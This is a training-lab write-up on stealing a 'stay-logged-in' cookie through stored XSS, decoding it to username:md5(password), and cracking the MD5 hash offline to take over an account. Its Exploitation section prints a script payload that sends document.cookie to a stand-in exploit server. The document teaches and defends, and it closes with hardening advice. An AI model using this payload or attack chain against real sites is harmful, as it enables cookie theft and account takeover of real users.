
## Lab Objective

Obtain Carlos's password by stealing the `stay-logged-in` cookie and cracking the password hash offline.

---

# Observations

- I have:
    
    - `wiener` account.
        
    - `carlos` username only.
        
- The login form contains:
    

```text
Stay logged in
```

- Login request:
    

```http
POST /login

username=wiener
password=peter
stay-logged-in=on
```

- Response:
    

```http
Set-Cookie:
stay-logged-in=d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
```

---

# Cookie Analysis

Decode Base64:

```text
d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
```

↓

```text
wiener:51dc30ddc473d43a6011e9ebba6ca770
```

The cookie format is:

```text
username:md5(password)
```

Cracking the MD5 hash:

```text
51dc30ddc473d43a6011e9ebba6ca770
```

↓

```text
password
```

This confirms the application stores an MD5 hash of the user's password inside the cookie.

---

# Exploitation

The application contains a Stored XSS vulnerability.

Injected JavaScript:

```html
<script>
fetch('https://YOUR-EXPLOIT-SERVER/exploit?cookie=' + encodeURIComponent(document.cookie));
</script>
```

The payload steals the victim's cookies and sends them to the Exploit Server.

---

# Exploit Flow

```text
Carlos visits the vulnerable page
        ↓
Stored XSS executes
        ↓
document.cookie is read
        ↓
stay-logged-in cookie is sent to Exploit Server
        ↓
Decode Base64
        ↓
Extract username:md5(password)
        ↓
Crack MD5 offline
        ↓
Login as Carlos
```

---

# Impact

- Password hash is exposed to the client.
    
- Weak hashing algorithm (MD5).
    
- Cookie is accessible via JavaScript (not HttpOnly).
    
- Stored XSS allows attackers to steal authentication data.
    
- Offline password cracking leads to full account takeover.
    

---

# Key Takeaways

- Inspect "Remember Me" / "Stay Logged In" cookies.
    
- Decode Base64 values.
    
- Check for embedded password hashes.
    
- Identify weak hashing algorithms (MD5, SHA1).
    
- Combine XSS with exposed cookies for account takeover.
    
- Sensitive authentication cookies should be HttpOnly and must never contain password hashes.